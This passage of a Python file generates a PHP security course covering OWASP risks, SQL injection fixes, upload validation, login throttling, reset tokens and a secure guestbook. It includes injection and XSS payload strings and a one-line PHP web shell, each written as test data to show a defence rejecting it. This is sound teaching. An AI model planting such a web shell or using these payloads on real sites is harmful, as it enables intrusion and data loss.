## The OWASP Top 10 (2021 edition) in one table

OWASP publishes a list of the most critical web application risk categories and revises it every few years.

| Category | Where this course addresses it |
|---|---|
| A01 Broken Access Control | Permission and ownership checks on every request (Lesson 2) |
| A02 Cryptographic Failures | HTTPS, `password_hash()`, no home-made crypto |
| A03 Injection (SQL, XSS, commands) | Prepared statements, output escaping |
| A04 Insecure Design | Threat-thinking before coding: lockouts, token rotation |
| A05 Security Misconfiguration | `display_errors` off, headers, upload folders |
| A06 Vulnerable and Outdated Components | `composer audit`, updates |
| A07 Identification and Authentication Failures | Login throttling, session regeneration |
| A08 Software and Data Integrity Failures | `composer.lock`, verified packages, never `unserialize()` user input |
| A09 Security Logging and Monitoring Failures | Log logins, lockouts and permission refusals |
| A10 Server-Side Request Forgery | Allow-list hosts before your server fetches a user-supplied URL |

## Common mistakes

- Building SQL with string concatenation "just for this one admin page".
- Binding a column name as a parameter and wondering why sorting does nothing.
- Trusting `$_FILES['file']['type']` or the file extension alone.
- Committing `.env` or `config.php` with real passwords.
- Leaving `display_errors=On` on a public server.
"""

L4_EX1 = C(
    "SQL injection and its fix",
    r"""<?php
declare(strict_types=1);

$db = new PDO('sqlite::memory:', null, null, [
    PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
    PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
]);
$db->exec('CREATE TABLE accounts (id INTEGER PRIMARY KEY, username TEXT NOT NULL, balance INTEGER NOT NULL)');
$db->exec("INSERT INTO accounts (username, balance) VALUES ('asha', 120), ('ben', 75), ('chen', 300)");

function find_unsafe(PDO $db, string $username): array
{
    $sql = "SELECT username, balance FROM accounts WHERE username = '$username'";
    echo "  SQL sent: $sql" . PHP_EOL;
    return $db->query($sql)->fetchAll();
}

function find_safe(PDO $db, string $username): array
{
    $stmt = $db->prepare('SELECT username, balance FROM accounts WHERE username = :username');
    $stmt->execute(['username' => $username]);
    return $stmt->fetchAll();
}

function list_accounts(PDO $db, string $sort): array
{
    $allowed = ['name' => 'username ASC', 'balance' => 'balance DESC'];
    $orderBy = $allowed[$sort] ?? $allowed['name'];
    return $db->query("SELECT username FROM accounts ORDER BY $orderBy")->fetchAll(PDO::FETCH_COLUMN);
}

$attack = "x' OR '1'='1";

$rows = find_unsafe($db, 'ben');
echo 'Unsafe, normal input: ' . count($rows) . ' row(s)' . PHP_EOL;
$rows = find_unsafe($db, $attack);
echo 'Unsafe, attack input: ' . count($rows) . ' row(s)' . PHP_EOL;

echo 'Safe, normal input: ' . count(find_safe($db, 'ben')) . ' row(s)' . PHP_EOL;
echo 'Safe, attack input: ' . count(find_safe($db, $attack)) . ' row(s)' . PHP_EOL;

echo 'Sorted by balance: ' . implode(', ', list_accounts($db, 'balance')) . PHP_EOL;
echo 'Malicious sort: ' . implode(', ', list_accounts($db, 'balance; DROP TABLE accounts')) . PHP_EOL;
echo 'Accounts left: ' . $db->query('SELECT COUNT(*) FROM accounts')->fetchColumn() . PHP_EOL;
""",
    r"""
  SQL sent: SELECT username, balance FROM accounts WHERE username = 'ben'
Unsafe, normal input: 1 row(s)
  SQL sent: SELECT username, balance FROM accounts WHERE username = 'x' OR '1'='1'
Unsafe, attack input: 3 row(s)
Safe, normal input: 1 row(s)
Safe, attack input: 0 row(s)
Sorted by balance: chen, asha, ben
Malicious sort: asha, ben, chen
Accounts left: 3
""",
    r"""
- `find_unsafe()` pastes the input into the SQL text and prints the statement it sends. With normal input it
  works, which is why this bug survives testing.
- The attack input closes the quote and adds `OR '1'='1'`: all three accounts are returned to a visitor who
  knows no username at all.
- `find_safe()` uses a named placeholder. The attack string is compared as a literal username, matches nothing,
  and returns 0 rows.
- `list_accounts()` cannot bind `ORDER BY` with a placeholder, so it looks the user's choice up in `$allowed`.
  Anything unknown, including an injection attempt, falls back to sorting by name. The table is untouched.
""",
)

L4_EX2 = C(
    "Validating form input and checking an upload",
    r"""<?php
declare(strict_types=1);

function validate_signup(array $input): array
{
    $errors = [];
    $username = trim((string) ($input['username'] ?? ''));
    if (preg_match('/^[a-z0-9_]{3,20}$/', $username) !== 1) {
        $errors['username'] = 'use 3-20 lowercase letters, digits or _';
    }
    $age = filter_var($input['age'] ?? null, FILTER_VALIDATE_INT,
        ['options' => ['min_range' => 13, 'max_range' => 120]]);
    if ($age === false) {
        $errors['age'] = 'must be a whole number from 13 to 120';
    }
    if (!in_array($input['country'] ?? '', ['IN', 'GB', 'US', 'DE'], true)) {
        $errors['country'] = 'choose a country from the list';
    }
    return $errors;
}

function check_upload(array $file): string
{
    if ($file['error'] !== UPLOAD_ERR_OK) {
        return 'rejected: upload error ' . $file['error'];
    }
    if ($file['size'] > 2_000_000) {
        return 'rejected: larger than 2 MB';
    }
    $allowed = ['png' => 'image/png', 'jpg' => 'image/jpeg', 'pdf' => 'application/pdf'];
    $extension = strtolower(pathinfo($file['name'], PATHINFO_EXTENSION));
    if (!isset($allowed[$extension])) {
        return "rejected: .$extension files are not allowed";
    }
    $realType = (new finfo(FILEINFO_MIME_TYPE))->file($file['tmp_name']);
    if ($realType !== $allowed[$extension]) {
        return "rejected: content is $realType";
    }
    return "accepted as $realType";
}

$forms = [
    ['username' => 'asha_k', 'age' => '29', 'country' => 'IN'],
    ['username' => 'A<script>', 'age' => '9', 'country' => 'XX'],
    ['username' => 'bo', 'age' => '30.5'],
];
foreach ($forms as $i => $form) {
    $errors = validate_signup($form);
    echo "Form $i: " . ($errors === [] ? 'valid' : json_encode($errors)) . PHP_EOL;
}

$dir = sys_get_temp_dir() . '/upload-demo';
@mkdir($dir);
file_put_contents("$dir/a", base64_decode(
    'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg=='));
file_put_contents("$dir/b", "<?php system(\$_GET['cmd']); ?>\n");

$uploads = [
    ['name' => 'avatar.PNG', 'type' => 'image/png', 'size' => filesize("$dir/a"), 'tmp_name' => "$dir/a", 'error' => UPLOAD_ERR_OK],
    ['name' => 'photo.png', 'type' => 'image/png', 'size' => filesize("$dir/b"), 'tmp_name' => "$dir/b", 'error' => UPLOAD_ERR_OK],
    ['name' => 'tool.exe', 'type' => 'image/png', 'size' => 1200, 'tmp_name' => "$dir/b", 'error' => UPLOAD_ERR_OK],
    ['name' => 'scan.pdf', 'type' => 'application/pdf', 'size' => 5_000_000, 'tmp_name' => "$dir/b", 'error' => UPLOAD_ERR_OK],
    ['name' => '', 'type' => '', 'size' => 0, 'tmp_name' => '', 'error' => UPLOAD_ERR_NO_FILE],
];
foreach ($uploads as $file) {
    echo str_pad($file['name'] === '' ? '(none)' : $file['name'], 12) . check_upload($file) . PHP_EOL;
}
""",
    r"""
Form 0: valid
Form 1: {"username":"use 3-20 lowercase letters, digits or _","age":"must be a whole number from 13 to 120","country":"choose a country from the list"}
Form 2: {"username":"use 3-20 lowercase letters, digits or _","age":"must be a whole number from 13 to 120","country":"choose a country from the list"}
avatar.PNG  accepted as image/png
photo.png   rejected: content is text/x-php
tool.exe    rejected: .exe files are not allowed
scan.pdf    rejected: larger than 2 MB
(none)      rejected: upload error 4
""",
    r"""
- `validate_signup()` collects one message per field. The username must match an **anchored** pattern
  (`^...$`), so `A<script>` fails as a whole rather than being "cleaned".
- `filter_var(..., FILTER_VALIDATE_INT, ...)` returns the integer or `false`. `'9'` is below the range and
  `'30.5'` is not an integer. A missing `country` falls back to `''`, which is not in the allow-list.
- The upload arrays have the same shape as an entry of `$_FILES`. Two temporary files are created: a real
  1x1 PNG image (decoded from base64) and a PHP script.
- `check_upload()` checks the error code, the size, the extension against an allow-list (lower-cased, so `.PNG`
  works) and then the **actual content** with `finfo`. The script named `photo.png` claims `image/png` in its
  `type` field, but `finfo` detects PHP source and it is rejected.
- `UPLOAD_ERR_NO_FILE` has the value 4. In a real handler you would finally call `move_uploaded_file()` with a
  name you generate yourself.
""",
)

LESSON4 = L(
    "SQL Injection, Validation and Secure Configuration", 55, L4_BODY, [L4_EX1, L4_EX2],
    links=links("owasp_sqli", "pdo_prepared", "filter_var"),
)

# ---------------------------------------------------------------------------------------------------------------
# Practice
# ---------------------------------------------------------------------------------------------------------------
P_BODY = r"""
## Learning objectives

- Apply password hashing, escaping, CSRF tokens and prepared statements in small, realistic programs.
- Recognise insecure code during review and explain the fix.

Work through the exercises in order. Each one says what to build and what the output should look like. Try it
yourself first; the solutions follow as complete programs. Request data is simulated with arrays, so every
solution runs from the command line.

## Exercise 1 (beginner): password policy checker

Write `password_problems(string $password, string $username): array` that returns a list of problems:

- shorter than 12 characters: `too short`,
- appears (case-insensitively) in a small list of common passwords: `too common`,
- contains the username (case-insensitively): `contains the username`.

Test it with `password`, `Asha2024!asha` (username `asha`) and `blue-river-lamp-7`.

## Exercise 2 (intermediate): render a comment wall safely

Given an array of comments with `author`, `website` and `text`, print an HTML list. Escape every value for its
context, link the author's name to their website only when it is an `http`/`https` URL, and turn line breaks in
the text into `<br>` **after** escaping (`nl2br(e($text))`).

## Exercise 3 (advanced): login throttling with a time window

Implement a `LoginThrottle` class that allows at most 3 failures per email within 300 seconds. The current time
is passed in as an integer, so the class is easy to test. Methods: `isBlocked(string $email, int $now): bool`,
`recordFailure(string $email, int $now): void`, `reset(string $email): void`. Failures older than the window must
stop counting.

## Exercise 4 (debugging): review this login script

The following code "works" in a demo, but has at least five security problems. Find them before reading on.

```php
<?php
$pdo = new PDO('mysql:host=localhost;dbname=app', 'root', 'Secret123');
$email = $_POST['email'];
$row = $pdo->query("SELECT * FROM users WHERE email = '$email'")->fetch();
if ($row && $row['password'] == md5($_POST['password'])) {
    $_SESSION['user'] = $row;
    echo "Welcome back, " . $row['name'];
} else {
    echo "No account for " . $_POST['email'];
}
```

Problems:

1. **Hard-coded root credentials** in the source: use a least-privilege account and read the password from the
   environment.
2. **SQL injection**: the email is pasted into the SQL. Use a prepared statement.
3. **MD5 password storage** and `==` comparison: use `password_hash()` / `password_verify()`.
4. **Session fixation**: no `session_regenerate_id(true)` after login; also `session_start()` is missing, and the
   whole row (including the hash) is stored in the session instead of the id.
5. **XSS**: `name` and the posted email are printed without escaping.
6. **User enumeration**: "No account for ..." reveals which emails exist.

The solution below is the corrected version, using SQLite so that it runs anywhere.

## Exercise 5 (real-world scenario): password reset tokens

Users who forget their password receive a link with a token. Build `PasswordResets` with `create(int $userId,
int $now): string` (returns the token to email), and `redeem(string $token, int $now): ?int` (returns the user id
once). Store only `hash('sha256', $token)` and an expiry 30 minutes ahead. A token can be used only once and
not after expiry.
"""

P_SOL1 = C(
    "Solution 1: password policy checker",
    r"""<?php
declare(strict_types=1);

const COMMON_PASSWORDS = ['password', '123456', '12345678', 'qwerty', 'letmein', 'iloveyou', 'admin'];

function password_problems(string $password, string $username): array
{
    $problems = [];
    if (mb_strlen($password) < 12) {
        $problems[] = 'too short';
    }
    if (in_array(strtolower($password), COMMON_PASSWORDS, true)) {
        $problems[] = 'too common';
    }
    if ($username !== '' && stripos($password, $username) !== false) {
        $problems[] = 'contains the username';
    }
    return $problems;
}

$tests = [['password', 'ben'], ['Asha2024!asha', 'asha'], ['blue-river-lamp-7', 'chen']];
foreach ($tests as [$password, $username]) {
    $problems = password_problems($password, $username);
    echo str_pad($password, 18) . ($problems === [] ? 'ok' : implode(', ', $problems)) . PHP_EOL;
}
""",
    r"""
password          too short, too common
Asha2024!asha     contains the username
blue-river-lamp-7 ok
""",
    r"""
- `mb_strlen()` counts characters rather than bytes, so passphrases with accented letters are measured fairly.
- `stripos()` searches case-insensitively and returns `false` when not found; compare with `!== false` because a
  match at position 0 returns `0`.
- `Asha2024!asha` is 13 characters, long enough, but contains `asha`.
""",
)

P_SOL2 = C(
    "Solution 2: safe comment wall",
    r"""<?php
declare(strict_types=1);

function e(string $value): string
{
    return htmlspecialchars($value, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}

function author_html(string $author, string $website): string
{
    $scheme = strtolower((string) parse_url($website, PHP_URL_SCHEME));
    if (in_array($scheme, ['http', 'https'], true)) {
        return '<a href="' . e($website) . '" rel="nofollow">' . e($author) . '</a>';
    }
    return e($author);
}

$comments = [
    ['author' => 'Mira', 'website' => 'https://mira.example', 'text' => "Great post!\nThanks."],
    ['author' => '<b>Max</b>', 'website' => 'javascript:alert(1)', 'text' => 'I <3 PHP & SQL'],
];

echo '<ul>' . PHP_EOL;
foreach ($comments as $c) {
    echo '  <li>' . author_html($c['author'], $c['website']) . ': '
        . str_replace("\n", '', nl2br(e($c['text']))) . '</li>' . PHP_EOL;
}
echo '</ul>' . PHP_EOL;
""",
    r"""
<ul>
  <li><a href="https://mira.example" rel="nofollow">Mira</a>: Great post!<br />Thanks.</li>
  <li>&lt;b&gt;Max&lt;/b&gt;: I &lt;3 PHP &amp; SQL</li>
</ul>
""",
    r"""
- The text is escaped first and `nl2br()` runs afterwards, so the `<br />` it inserts is real HTML while
  everything the user typed stays text. The other order would escape the `<br />` too.
- `nl2br()` keeps the original newline after `<br />`; `str_replace()` removes it so each comment stays on
  one line of output.
- Max's `javascript:` website is ignored, and his name is shown escaped and without a link.
- `rel="nofollow"` tells search engines not to reward spam links in comments.
""",
)

P_SOL3 = C(
    "Solution 3: login throttling with a time window",
    r"""<?php
declare(strict_types=1);

final class LoginThrottle
{
    /** @var array<string, list<int>> */
    private array $failures = [];

    public function __construct(private int $maxFailures = 3, private int $windowSeconds = 300)
    {
    }

    private function recent(string $email, int $now): array
    {
        $key = strtolower($email);
        $this->failures[$key] = array_values(array_filter(
            $this->failures[$key] ?? [],
            fn (int $t): bool => $t > $now - $this->windowSeconds
        ));
        return $this->failures[$key];
    }

    public function isBlocked(string $email, int $now): bool
    {
        return count($this->recent($email, $now)) >= $this->maxFailures;
    }

    public function recordFailure(string $email, int $now): void
    {
        $this->recent($email, $now);
        $this->failures[strtolower($email)][] = $now;
    }

    public function reset(string $email): void
    {
        unset($this->failures[strtolower($email)]);
    }
}

$throttle = new LoginThrottle();
foreach ([0, 10, 20] as $t) {
    $throttle->recordFailure('asha@example.com', $t);
}
$checks = [25, 299, 310, 330];
foreach ($checks as $t) {
    echo "t=$t blocked: " . var_export($throttle->isBlocked('ASHA@example.com', $t), true) . PHP_EOL;
}
$throttle->recordFailure('ben@example.com', 400);
$throttle->reset('ben@example.com');
echo 'ben after reset blocked: ' . var_export($throttle->isBlocked('ben@example.com', 401), true) . PHP_EOL;
""",
    r"""
t=25 blocked: true
t=299 blocked: true
t=310 blocked: false
t=330 blocked: false
ben after reset blocked: false
""",
    r"""
- Failures are stored as timestamps per lower-cased email. `recent()` drops timestamps that are not newer than
  `now - 300`, so old failures stop counting automatically.
- At t=299 all three failures (0, 10, 20) are still inside the window. At t=310 the failure at t=0 and at t=10
  have expired (310 - 300 = 10, and only values greater than 10 count), leaving one.
- Passing `$now` in instead of calling `time()` makes the class deterministic and testable; production code
  passes `time()`.
- A production version stores the counters in a database or Redis and also counts per IP address, so an attacker
  cannot try one password against thousands of accounts.
""",
)

P_SOL4 = C(
    "Solution 4: the login script, fixed",
    r"""<?php
declare(strict_types=1);

function e(string $value): string
{
    return htmlspecialchars($value, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}

function login(PDO $pdo, array &$session, array $post): string
{
    $stmt = $pdo->prepare('SELECT id, name, password_hash FROM users WHERE email = :email');
    $stmt->execute(['email' => strtolower(trim((string) ($post['email'] ?? '')))]);
    $row = $stmt->fetch(PDO::FETCH_ASSOC);

    if ($row === false || !password_verify((string) ($post['password'] ?? ''), $row['password_hash'])) {
        return 'Invalid email or password.';
    }
    // In a web request: session_regenerate_id(true); here we simulate a new session array.
    $session = ['user_id' => $row['id']];
    return 'Welcome back, ' . e($row['name']);
}

$pdo = new PDO('sqlite::memory:', null, null, [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION]);
$pdo->exec('CREATE TABLE users (id INTEGER PRIMARY KEY, email TEXT UNIQUE, name TEXT, password_hash TEXT)');
$insert = $pdo->prepare('INSERT INTO users (email, name, password_hash) VALUES (?, ?, ?)');
$insert->execute(['kim@example.com', 'Kim <Admin>', password_hash('river-stone-42', PASSWORD_DEFAULT)]);

$session = ['user_id' => null, 'planted_by' => 'attacker'];
echo login($pdo, $session, ['email' => 'kim@example.com', 'password' => 'river-stone-42']) . PHP_EOL;
echo 'Session now: ' . json_encode($session) . PHP_EOL;
echo login($pdo, $session, ['email' => "' OR '1'='1", 'password' => 'x']) . PHP_EOL;
echo login($pdo, $session, ['email' => '<script>@x.com', 'password' => 'x']) . PHP_EOL;
""",
    r"""
Welcome back, Kim &lt;Admin&gt;
Session now: {"user_id":1}
Invalid email or password.
Invalid email or password.
""",
    r"""
- The query uses a named placeholder; the injection attempt is just an unknown email.
- `password_verify()` replaces the MD5 comparison, and both failure cases give the same message.
- After a successful login the session is replaced with a fresh one containing only the user id: the
  attacker's planted data is gone. In a real request this is `session_regenerate_id(true)` followed by
  `$_SESSION['user_id'] = ...`.
- The name is escaped on output (`Kim &lt;Admin&gt;`), and the posted email is never echoed back.
- Database credentials no longer appear in this logic; in production they come from the environment.
""",
)

P_SOL5 = C(
    "Solution 5: one-time password reset tokens",
    r"""<?php
declare(strict_types=1);

final class PasswordResets
{
    private const LIFETIME = 1800;

    /** @var array<string, array{user_id: int, expires: int}> keyed by sha256(token) */
    private array $rows = [];

    public function create(int $userId, int $now): string
    {
        $token = bin2hex(random_bytes(32));
        $this->rows[hash('sha256', $token)] = ['user_id' => $userId, 'expires' => $now + self::LIFETIME];
        return $token;
    }

    public function redeem(string $token, int $now): ?int
    {
        $key = hash('sha256', $token);
        $row = $this->rows[$key] ?? null;
        if ($row === null) {
            return null;
        }
        unset($this->rows[$key]);
        return $now <= $row['expires'] ? $row['user_id'] : null;
    }
}

$resets = new PasswordResets();
$token = $resets->create(7, 1000);
echo 'Token length: ' . strlen($token) . PHP_EOL;
echo 'Redeem at t=1500: ' . var_export($resets->redeem($token, 1500), true) . PHP_EOL;
echo 'Redeem again: ' . var_export($resets->redeem($token, 1501), true) . PHP_EOL;

$late = $resets->create(8, 1000);
echo 'Redeem after expiry: ' . var_export($resets->redeem($late, 2801), true) . PHP_EOL;
echo 'Unknown token: ' . var_export($resets->redeem(str_repeat('f', 64), 1000), true) . PHP_EOL;
""",
    r"""
Token length: 64
Redeem at t=1500: 7
Redeem again: NULL
Redeem after expiry: NULL
Unknown token: NULL
""",
    r"""
- The token is 32 random bytes (64 hex characters). Only its SHA-256 is stored, so a leaked table contains no
  usable reset links. A fast hash is fine here because the token is long and random, unlike a password.
- Looking the row up by the hash is safe: the attacker would need the token to compute it.
- `redeem()` deletes the row before checking the expiry, so a token works at most once.
- The token created at t=1000 expires at t=2800, so t=2801 is too late.
- After a successful reset, a real application also ends the user's other sessions and remember-me tokens.
""",
)

PRACTICE = L(
    "Authentication and Security Practice Lab", 75, P_BODY, [P_SOL1, P_SOL2, P_SOL3, P_SOL4, P_SOL5],
    links=links("owasp_passwords", "random_bytes"),
)

# ---------------------------------------------------------------------------------------------------------------
# Quiz
# ---------------------------------------------------------------------------------------------------------------
QUIZ_BODY = r"""
## Learning objectives

- Check your understanding of password storage, sessions, authorisation, XSS, CSRF, SQL injection and uploads.

Answer every question before opening the answer key at the end. Aim for at least 8 out of 10.
"""

QUIZ = [
    Q("mcq", "Which call should you use to store a user's new password?",
      1,
      "`password_hash()` adds a random salt and uses a slow, tunable algorithm. MD5 and SHA-256 are fast "
      "general-purpose hashes; base64 is an encoding, not a hash.",
      options=["md5($password)", "password_hash($password, PASSWORD_DEFAULT)",
               "hash('sha256', $password)", "base64_encode($password)"]),
    Q("truefalse", "Calling `password_hash('secret', PASSWORD_DEFAULT)` twice returns the same string both times.",
      False,
      "Each call generates a new random salt, so the hashes differ. That is why you must use `password_verify()` "
      "instead of comparing hashes."),
    Q("output", "What does this print?",
      "&lt;b&gt;Tom &amp; Jerry&lt;/b&gt;",
      "`htmlspecialchars()` converts `<`, `>` and `&` into entities, so the browser shows the tags as text.",
      code="<?php\necho htmlspecialchars('<b>Tom & Jerry</b>');"),
    Q("multi", "Which measures help against cross-site request forgery? (choose all that apply)",
      [0, 1, 3],
      "A secret per-session token compared with `hash_equals()`, `SameSite` cookies and never changing state with "
      "GET all help. Prepared statements protect against SQL injection, not CSRF.",
      options=["A hidden CSRF token checked with hash_equals()", "Session cookies with SameSite=Lax or Strict",
               "Prepared statements", "Performing state changes only with POST/PUT/DELETE, never GET"]),
    Q("fill", "To defeat session fixation, call ______ immediately after a successful login.",
      "session_regenerate_id(true)",
      "It issues a new session id and (with `true`) deletes the old session, so an id known to an attacker "
      "becomes useless."),
    Q("debug", "This lookup works in testing. What is wrong, and how do you fix it?",
      "The email is concatenated into the SQL string, allowing SQL injection. Use a prepared statement: "
      "`$stmt = $pdo->prepare('SELECT * FROM users WHERE email = ?'); $stmt->execute([$email]);`",
      "Any value inserted into SQL text can change the query; placeholders send the value separately as data.",
      code="<?php\n$email = $_GET['email'];\n$user = $pdo->query(\"SELECT * FROM users WHERE email = '$email'\")->fetch();"),
    Q("mcq", "Why compare secret tokens with `hash_equals()` instead of `===`?",
      2,
      "`===` can stop at the first different character, so response timing leaks how much of a guess was right. "
      "`hash_equals()` takes the same time regardless.",
      options=["It is faster", "It ignores letter case", "It compares in constant time, preventing timing attacks",
               "It hashes both values with SHA-256 first"]),
    Q("short", "Why should a login form answer \"invalid email or password\" for both an unknown email and a wrong "
      "password?",
      "So attackers cannot discover which email addresses have accounts (user enumeration).",
      "Different messages reveal registered accounts, which helps targeted password guessing and phishing."),
    Q("truefalse", "The `type` value in `$_FILES['avatar']` is reliable because PHP detects it from the file.",
      False,
      "The browser (or attacker) sends that value. Check the real content with `finfo` and use an extension "
      "allow-list."),
    Q("mcq", "A user picks the sort column for a report. How do you put it into `ORDER BY` safely?",
      3,
      "Placeholders only bind values, not identifiers. Mapping the user's choice through an allow-list of known "
      "column names is the safe approach.",
      options=["Bind it with a :column placeholder", "Escape it with htmlspecialchars()",
               "Remove spaces and semicolons from it", "Look it up in an allow-list of permitted columns"]),
]

QUIZ_LESSON = L("Authentication and Security Quiz", 25, QUIZ_BODY, quiz=QUIZ)

# ---------------------------------------------------------------------------------------------------------------
# Assignment
# ---------------------------------------------------------------------------------------------------------------
ASSIGN_BODY = r"""
## Learning objectives

- Combine password hashing, sessions, CSRF protection, authorisation, prepared statements and escaping in one
  small application.

## The scenario

A community group wants a guestbook where members sign in and leave messages. Moderators may delete any
message; members may delete only their own. The organiser had a bad experience with a previous site that was
defaced through a script in a message, so security is the main acceptance criterion.

Request data is simulated: the session is an array passed by reference, and form posts are arrays. This lets
the program run on the command line and makes every rule testable.
"""

ASSIGNMENT = A(
    "Secure guestbook",
    "Build a `Guestbook` class backed by PDO (SQLite in memory) that supports registration, login, posting and "
    "deleting messages and rendering the message list as HTML. Then write a script that demonstrates every rule "
    "with simulated requests, including attacks that must fail.",
    [
        "Tables `users` (id, name UNIQUE, password_hash, role `member`|`moderator`) and `messages` (id, user_id, body).",
        "`register(name, password, role)` stores `password_hash()`; names are 3-20 characters of `[a-z0-9_]`, passwords at least 10 characters.",
        "`login(array &$session, name, password)` verifies with `password_verify()`, uses one generic failure message and replaces the session (simulating `session_regenerate_id(true)`) with the user id and a new CSRF token.",
        "`post(array $session, array $form)` and `delete(array $session, array $form)` require a logged-in session and a valid CSRF token compared with `hash_equals()`.",
        "Messages are 1-500 characters; deleting is allowed for the author or a moderator, otherwise `403`.",
        "All SQL uses prepared statements; `render()` escapes every user value with `htmlspecialchars(..., ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8')`.",
        "The demo prints the outcome of: two registrations, a failed and a successful login, a post containing `<script>`, a post without a token, a member deleting someone else's message, a moderator deleting it, and the final HTML.",
    ],
    [
        ("Passwords hashed and verified correctly, generic login failure message", 15),
        ("Session replaced at login, CSRF token generated and checked with hash_equals()", 20),
        ("Authorisation: logged-in check and ownership/moderator rule for delete", 20),
        ("Prepared statements for every query, no SQL built from input", 15),
        ("Output escaping in render() for all user data", 15),
        ("Validation of names, passwords and message length with clear messages", 10),
        ("Readable code and a demo that shows each rule", 5),
    ],
    [
        "Return short status strings such as `201 created` or `403 forbidden` from each method; they make the demo easy to read.",
        "Keep a private `requireUser(array $session, array $form): ?int` helper that checks both login and CSRF token.",
        "Generate the CSRF token with `bin2hex(random_bytes(32))` and never print it.",
        "Use `fetchAll(PDO::FETCH_ASSOC)` with a `JOIN` to load messages together with author names.",
    ],
    C(
        "Secure guestbook",
        r"""<?php
declare(strict_types=1);

final class Guestbook
{
    public function __construct(private PDO $db)
    {
        $db->exec('CREATE TABLE users (id INTEGER PRIMARY KEY, name TEXT NOT NULL UNIQUE,
                   password_hash TEXT NOT NULL, role TEXT NOT NULL)');
        $db->exec('CREATE TABLE messages (id INTEGER PRIMARY KEY, user_id INTEGER NOT NULL, body TEXT NOT NULL)');
    }

    public function register(string $name, string $password, string $role = 'member'): string
    {
        if (preg_match('/^[a-z0-9_]{3,20}$/', $name) !== 1) {
            return '422 invalid name';
        }
        if (strlen($password) < 10) {
            return '422 password too short';
        }
        if (!in_array($role, ['member', 'moderator'], true)) {
            return '422 invalid role';
        }
        $stmt = $this->db->prepare('INSERT OR IGNORE INTO users (name, password_hash, role) VALUES (?, ?, ?)');
        $stmt->execute([$name, password_hash($password, PASSWORD_DEFAULT), $role]);
        return $stmt->rowCount() === 1 ? '201 registered' : '409 name taken';
    }

    public function login(array &$session, string $name, string $password): string
    {
        $stmt = $this->db->prepare('SELECT id, password_hash FROM users WHERE name = ?');
        $stmt->execute([$name]);
        $user = $stmt->fetch(PDO::FETCH_ASSOC);
        if ($user === false || !password_verify($password, $user['password_hash'])) {
            return '401 invalid name or password';
        }
        $session = ['user_id' => (int) $user['id'], 'csrf' => bin2hex(random_bytes(32))];
        return '200 logged in';
    }

    private function requireUser(array $session, array $form): ?int
    {
        $token = $form['csrf'] ?? null;
        if (!isset($session['user_id'], $session['csrf']) || !is_string($token)
            || !hash_equals($session['csrf'], $token)) {
            return null;
        }
        return $session['user_id'];
    }

    public function post(array $session, array $form): string
    {
        $userId = $this->requireUser($session, $form);
        if ($userId === null) {
            return '403 forbidden';
        }
        $body = trim((string) ($form['body'] ?? ''));
        if ($body === '' || mb_strlen($body) > 500) {
            return '422 message must be 1-500 characters';
        }
        $this->db->prepare('INSERT INTO messages (user_id, body) VALUES (?, ?)')->execute([$userId, $body]);
        return '201 message #' . $this->db->lastInsertId();
    }

    public function delete(array $session, array $form): string
    {
        $userId = $this->requireUser($session, $form);
        if ($userId === null) {
            return '403 forbidden';
        }
        $stmt = $this->db->prepare('SELECT m.user_id, u.role FROM messages m, users u WHERE m.id = ? AND u.id = ?');
        $stmt->execute([(int) ($form['id'] ?? 0), $userId]);
        $row = $stmt->fetch(PDO::FETCH_ASSOC);
        if ($row === false) {
            return '404 not found';
        }
        if ((int) $row['user_id'] !== $userId && $row['role'] !== 'moderator') {
            return '403 not your message';
        }
        $this->db->prepare('DELETE FROM messages WHERE id = ?')->execute([(int) $form['id']]);
        return '200 deleted';
    }

    public function render(): string
    {
        $rows = $this->db->query('SELECT m.id, u.name, m.body FROM messages m JOIN users u ON u.id = m.user_id
                                  ORDER BY m.id')->fetchAll(PDO::FETCH_ASSOC);
        $html = "<ul>\n";
        foreach ($rows as $row) {
            $html .= '  <li>#' . $row['id'] . ' <strong>' . self::e($row['name']) . '</strong>: '
                . self::e($row['body']) . "</li>\n";
        }
        return $html . '</ul>';
    }

    private static function e(string $value): string
    {
        return htmlspecialchars($value, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
    }
}

$db = new PDO('sqlite::memory:', null, null, [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION]);
$book = new Guestbook($db);

echo 'register lena: ' . $book->register('lena', 'garden-path-12') . PHP_EOL;
echo 'register omar (moderator): ' . $book->register('omar', 'harbour-light-9', 'moderator') . PHP_EOL;
echo 'register lena again: ' . $book->register('lena', 'another-pass-1') . PHP_EOL;
echo 'register bad name: ' . $book->register('Lena!', 'garden-path-12') . PHP_EOL;

$lena = [];
echo 'lena wrong password: ' . $book->login($lena, 'lena', 'garden-path-13') . PHP_EOL;
echo 'lena login: ' . $book->login($lena, 'lena', 'garden-path-12') . PHP_EOL;
$omar = [];
echo 'omar login: ' . $book->login($omar, 'omar', 'harbour-light-9') . PHP_EOL;

echo 'lena posts: ' . $book->post($lena, ['csrf' => $lena['csrf'], 'body' => 'Hello <script>alert(1)</script> & welcome!']) . PHP_EOL;
echo 'omar posts: ' . $book->post($omar, ['csrf' => $omar['csrf'], 'body' => "Meeting on Friday, don't forget."]) . PHP_EOL;
echo 'forged post (no token): ' . $book->post($lena, ['body' => 'Buy cheap pills']) . PHP_EOL;
echo 'empty post: ' . $book->post($lena, ['csrf' => $lena['csrf'], 'body' => '   ']) . PHP_EOL;
echo 'lena deletes #2: ' . $book->delete($lena, ['csrf' => $lena['csrf'], 'id' => '2']) . PHP_EOL;
echo 'lena uses omar token: ' . $book->delete($lena, ['csrf' => $omar['csrf'], 'id' => '1']) . PHP_EOL;
echo 'omar deletes #9: ' . $book->delete($omar, ['csrf' => $omar['csrf'], 'id' => '9']) . PHP_EOL;
echo 'omar deletes #1: ' . $book->delete($omar, ['csrf' => $omar['csrf'], 'id' => '1']) . PHP_EOL;
echo 'lena posts again: ' . $book->post($lena, ['csrf' => $lena['csrf'], 'body' => 'Sorry, plain text only now.']) . PHP_EOL;
echo $book->render() . PHP_EOL;
""",
        r"""
register lena: 201 registered
register omar (moderator): 201 registered
register lena again: 409 name taken
register bad name: 422 invalid name
